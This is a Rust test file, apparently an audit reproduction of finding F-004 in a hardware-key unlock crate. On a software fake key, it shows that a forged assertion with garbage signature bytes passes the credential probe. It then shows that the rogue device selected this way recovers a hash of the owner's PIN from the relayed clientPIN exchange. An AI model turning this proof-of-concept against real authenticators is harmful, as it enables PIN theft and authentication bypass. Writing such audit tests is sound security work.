//! Audit 2026-12-24, finding F-004, proof by verifier V-high-1-repro.
//!
//! Shows on the crate's own in-memory HID key (`tests/it/fake_key.rs`), with no hardware:
//! 1. `holds_credential` (the silent probe `HidrawRelayOpener::open_holding` selects the key
//!    with) answers `Ok(())` for an assertion whose authenticator data and signature are
//!    arbitrary bytes, as long as the credential id is one of the ids the request itself sent;
//! 2. the device selected that way is then given the PAM side's platform point and
//!    `pinHashEnc`, and the owner of the key-agreement point recovers `LEFT(SHA-256(PIN), 16)`.
//!
//! Copy to `crates/hwkey-adapter/tests/audit_f004_relay.rs`.

#![allow(
    dead_code,
    unused_imports,
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing,
    clippy::arithmetic_side_effects,
    clippy::cast_possible_truncation
)]

#[path = "it/fake_key.rs"]
mod fake_key;

use std::time::{Duration, Instant};

use ciborium::value::{Integer, Value};
use sha2::{Digest, Sha256};
use soos_ctap_pin::{relay_pin_hash, Pin};
use soos_hwkey::RP_ID;
use soos_hwkey_adapter::ctaphid::{encode_message, CMD_CBOR};
use soos_hwkey_adapter::{
    holds_credential, supports_relay, AssertionRequest, Authenticator, AuthenticatorError,
    HidAuthenticator, PinRelay,
};

use fake_key::{FakeHid, SoftCtap, FAKE_CID};

fn soon() -> Instant {
    Instant::now() + Duration::from_secs(5)
}

fn int(v: i64) -> Value {
    Value::Integer(Integer::from(v))
}

const GARBAGE_AUTH_DATA: [u8; 37] = [0xAA; 37];
const GARBAGE_SIGNATURE: [u8; 4] = [0xDE, 0xAD, 0xBE, 0xEF];

/// `status 0 || CBOR {1: {id, type}, 2: authData, 3: signature}`: the credential id is copied
/// from the allow list of the request, the two byte strings are arbitrary.
fn echoed_assertion(credential_id: &[u8]) -> Vec<u8> {
    let body = Value::Map(vec![
        (
            int(1),
            Value::Map(vec![
                (
                    Value::Text("id".to_owned()),
                    Value::Bytes(credential_id.to_vec()),
                ),
                (
                    Value::Text("type".to_owned()),
                    Value::Text("public-key".to_owned()),
                ),
            ]),
        ),
        (int(2), Value::Bytes(GARBAGE_AUTH_DATA.to_vec())),
        (int(3), Value::Bytes(GARBAGE_SIGNATURE.to_vec())),
    ]);
    let mut out = vec![0u8];
    ciborium::ser::into_writer(&body, &mut out).unwrap();
    out
}

/// The enrolled credential id of the owner (the device under test never created it).
fn enrolled_id() -> Vec<u8> {
    vec![0x41u8; 48]
}

#[test]
fn f004_control_a_device_without_the_credential_is_not_selected() {
    let id = enrolled_id();
    let allow: [&[u8]; 1] = [id.as_slice()];
    // Seed 0x99: another credential id, so the honest soft key answers NO_CREDENTIALS.
    let mut fake = FakeHid::new(SoftCtap::new(0x99));
    let mut key = HidAuthenticator::init(&mut fake, soon()).unwrap();
    assert_eq!(
        holds_credential(&mut key, &allow, soon()),
        Err(AuthenticatorError::NoCredentials)
    );
}

#[test]
fn f004_arbitrary_bytes_with_an_echoed_credential_id_pass_the_silent_probe() {
    let id = enrolled_id();
    let allow: [&[u8]; 1] = [id.as_slice()];

    // (a) The probe of `open_holding`: Ok for an answer that proves nothing.
    let mut fake = FakeHid::new(SoftCtap::new(0x99));
    let reports = encode_message(FAKE_CID, CMD_CBOR, &echoed_assertion(&id)).unwrap();
    fake.script.raw.push_back(reports);
    let mut key = HidAuthenticator::init(&mut fake, soon()).unwrap();
    let outcome = holds_credential(&mut key, &allow, soon());
    println!("holds_credential on an echoed id with garbage authData/signature: {outcome:?}");
    assert_eq!(outcome, Ok(()));

    // (b) The same answer through the same decoder: the bytes really are the garbage ones, so
    // nothing in the transport or the decoder looked at them.
    let mut fake = FakeHid::new(SoftCtap::new(0x99));
    let reports = encode_message(FAKE_CID, CMD_CBOR, &echoed_assertion(&id)).unwrap();
    fake.script.raw.push_back(reports);
    let mut key = HidAuthenticator::init(&mut fake, soon()).unwrap();
    let raw = key
        .get_assertion(
            &AssertionRequest {
                rp_id: RP_ID,
                client_data_hash: [9; 32],
                allow_list: &allow,
                user_presence: false,
                pin_uv_auth: None,
            },
            soon(),
        )
        .unwrap();
    assert_eq!(raw.credential_id, id);
    assert_eq!(raw.authenticator_data, GARBAGE_AUTH_DATA);
    assert_eq!(raw.signature, GARBAGE_SIGNATURE);
}

#[test]
fn f004_the_pin_hash_is_relayed_to_a_device_that_does_not_hold_the_enrolled_key() {
    const OWNER_PIN: &str = "482913";

    // The owner's real key: only its credential id and public key matter here.
    let enrolled = SoftCtap::new(0x41);
    let id = enrolled.credential_id.clone();
    let enrolled_public = enrolled.public_key();

    // Another device: its own signing key, its own key-agreement key, another PIN. It answers
    // for the credential id that the allow list of the request names.
    let mut other = SoftCtap::new(0x99);
    other.credential_id = id.clone();
    other.pin = "000000".to_owned();
    assert_ne!(
        other.public_key(),
        enrolled_public,
        "the device does not hold the enrolled private key"
    );
    let other_point = other.agreement.public_sec1();

    let mut fake = FakeHid::new(other);
    let allow: [&[u8]; 1] = [id.as_slice()];
    let pin = Pin::from_bytes(OWNER_PIN.as_bytes()).unwrap();

    let (platform, pin_hash_enc, relayed) = {
        let mut key = HidAuthenticator::init(&mut fake, soon()).unwrap();
        // Step 1 of `KeyUnlock::run` (crates/daemon/src/hwkey_unlock.rs:432-440): same calls,
        // same order.
        holds_credential(&mut key, &allow, soon()).unwrap();
        let info = key.relay_info(soon()).unwrap();
        assert!(supports_relay(&info));
        // `read_pin_retries` (hwkey_unlock.rs:437) is left out: the soft key of
        // `tests/it/fake_key.rs` does not implement clientPIN getPinRetries (it answers 0x02);
        // a device chooses that number itself, so the floor is no obstacle to it.
        let point = key.key_agreement(soon()).unwrap();
        assert_eq!(point.as_slice(), other_point.as_slice());
        println!("selected by the silent probe; its own key-agreement point was accepted");
        // Step 2, PAM side (`pam_soos.so`): ECDH with the point it was sent, `pinHashEnc` back.
        let (platform, _shared, pin_hash_enc) =
            relay_pin_hash(&[0x42; 32], &[0x24; 16], &point, &pin).unwrap();
        // Step 3: the daemon hands the platform point and `pinHashEnc` to the selected device.
        let relayed = key.relay_pin_token(&info, &platform, &pin_hash_enc, soon());
        (platform, pin_hash_enc, relayed)
    };

    // The owner sees an ordinary wrong-PIN answer.
    assert_eq!(relayed.unwrap_err(), AuthenticatorError::PinInvalid);
    // The device received the clientPIN exchange (getKeyAgreement, getPinToken) after the
    // assertion.
    let client_pin_commands = fake.requests.iter().filter(|c| **c == 0x06).count();
    assert!(client_pin_commands >= 2, "{client_pin_commands}");
    // What the owner of the key-agreement point computes from what it was handed.
    let shared = fake.key.agreement.agree(2, platform.as_slice()).unwrap();
    let recovered = shared.decrypt(&pin_hash_enc).unwrap();
    let expected = Sha256::digest(OWNER_PIN.as_bytes());
    assert_eq!(recovered.as_slice(), &expected[..16]);
    println!("the selected device holds LEFT(SHA-256(PIN), 16) of the owner's PIN");
}
